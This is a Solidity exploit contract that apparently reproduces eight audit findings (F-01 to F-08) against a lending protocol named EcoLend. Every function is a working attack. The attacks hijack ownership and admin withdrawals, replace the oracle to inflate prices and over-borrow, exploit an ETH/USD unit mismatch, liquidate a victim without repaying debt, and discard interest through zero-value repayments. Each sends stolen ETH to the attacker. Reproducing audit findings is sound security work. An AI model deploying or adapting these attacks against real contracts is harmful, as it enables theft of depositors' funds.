
// SPDX-License-Identifier: MIT
pragma solidity 0.8.20;

import { IEcoLend } from "../interfaces/IEcoLend.sol";

/// @notice Minimal interface for MaliciousOracle used in F-02 price inflation attacks.
interface IMaliciousOracle {
    function setPrice(uint256 newPrice) external;
}

/// @title EcoLendAttaquant — Shared Exploit Contract
/// @notice Implements one reproducible attack entry point per audit finding (F-01 through F-08).
/// @dev Ownership split:
///      Rami: F-01, F-02, F-03, F-06, F-08
///      Rayen: F-04, F-05, F-07
contract EcoLendAttaquant {
    IEcoLend public immutable TARGET;
    address public immutable ATTACKER;

    error NotImplemented();
    error OnlyAttacker();
    error EthForwardFailed();
    error DirectEthFailed();
    error F07InitialCollateralRequired();
    error F07UnexpectedEth();

    modifier onlyAttacker() {
        if (msg.sender != ATTACKER) revert OnlyAttacker();
        _;
    }

    constructor(address target_) {
        TARGET = IEcoLend(target_);
        ATTACKER = msg.sender;
    }

    // =========================================================================
    // RAMI'S ATTACKS — F-01, F-02, F-03, F-06, F-08
    // =========================================================================

    /// @notice [F-01] Hijacks protocol ownership via unprotected transfererPropriete().
    function attackF01_takeOwnership() external onlyAttacker {
        TARGET.transfererPropriete(ATTACKER);
    }

    /// @notice [F-01] Drains protocol ETH via unprotected retirerFondsAdmin().
    function attackF01_drainAdminFunds(uint256 amount) external onlyAttacker {
        TARGET.retirerFondsAdmin(amount);
        _forwardAllEthToAttacker();
    }

    /// @notice [F-01] Replaces the price oracle via unprotected modifierOracle().
    function attackF01_hijackOracle(address maliciousOracle) external onlyAttacker {
        TARGET.modifierOracle(maliciousOracle);
    }

    /// @notice [F-02] Points EcoLend at a malicious oracle, inflates ETH price,
    ///         deposits minimal collateral, borrows, and forwards the borrowed ETH.
    function attackF02_inflateOracleAndDrain(
        address maliciousOracle,
        uint256 fakePrice,
        uint256 borrowAmount
    ) external payable onlyAttacker {
        TARGET.modifierOracle(maliciousOracle);
        IMaliciousOracle(maliciousOracle).setPrice(fakePrice);
        TARGET.deposerGarantie{ value: msg.value }();
        TARGET.emprunter(borrowAmount);
        _forwardAllEthToAttacker();
    }

    /// @notice [F-03] Front-runs post-deployment oracle initialization.
    function attackF03_frontRunOracleInit(address maliciousOracle) external onlyAttacker {
        TARGET.modifierOracle(maliciousOracle);
    }

    /// @notice [F-06] Sets invalid risk parameters.
    function attackF06_setInvalidParameters(
        uint256 newSeuil,
        uint256 newRatio,
        uint256 newTaux
    ) external onlyAttacker {
        TARGET.modifierSeuilLiquidation(newSeuil);
        TARGET.modifierRatioEmprunt(newRatio);
        TARGET.modifierTauxInteret(newTaux);
    }

    /// @notice [F-08] Sends raw ETH directly to target's receive().
    function attackF08_sendDirectEth() external payable onlyAttacker {
        (bool ok,) = payable(address(TARGET)).call{ value: msg.value }("");
        if (!ok) revert DirectEthFailed();
    }

    function _forwardAllEthToAttacker() internal {
        uint256 bal = address(this).balance;
        if (bal > 0) {
            (bool ok,) = payable(ATTACKER).call{ value: bal }("");
            if (!ok) revert EthForwardFailed();
        }
    }

    // =========================================================================
    // RAYEN'S ATTACKS — F-04, F-05, F-07
    // =========================================================================

    /// @notice [F-04] Exploits ETH/USD unit mismatch to borrow far above true collateral value.
    function attackF04_overborrowUnitMismatch(uint256 borrowAmount)
        external
        payable
        onlyAttacker
    {
        TARGET.deposerGarantie{ value: msg.value }();
        TARGET.emprunter(borrowAmount);
        _forwardAllEthToAttacker();
    }

    /// @notice [F-05] Liquidates a victim position without repaying any debt.
    function attackF05_freeLiquidation(address victim) external onlyAttacker {
        TARGET.liquiderPosition(victim);
        _forwardAllEthToAttacker();
    }

    /// @notice [F-07] Creates a small debt, then repeatedly triggers zero-value
    ///         repayments to discard fractional interest in the vulnerable protocol.
    /// @dev First call: send collateral. Later calls: send no ETH.
    function attackF07_interestAccrualDrift() external payable onlyAttacker {
        uint256 currentDebt = TARGET.montantEmprunte(address(this));

        if (currentDebt == 0) {
            if (msg.value == 0) revert F07InitialCollateralRequired();

            TARGET.deposerGarantie{ value: msg.value }();

            uint256 borrowAmount =
                (msg.value * TARGET.ratioEmpruntMax()) / 100;

            if (borrowAmount == 0) revert F07InitialCollateralRequired();

            TARGET.emprunter(borrowAmount);
            _forwardAllEthToAttacker();
        } else {
            if (msg.value != 0) revert F07UnexpectedEth();

            // Vulnerable EcoLend accepts zero-value repayment and accrues interest.
            // Its integer division discards the fractional interest on every call.
            TARGET.rembourserEmprunt();
        }
    }

    receive() external payable {}
}
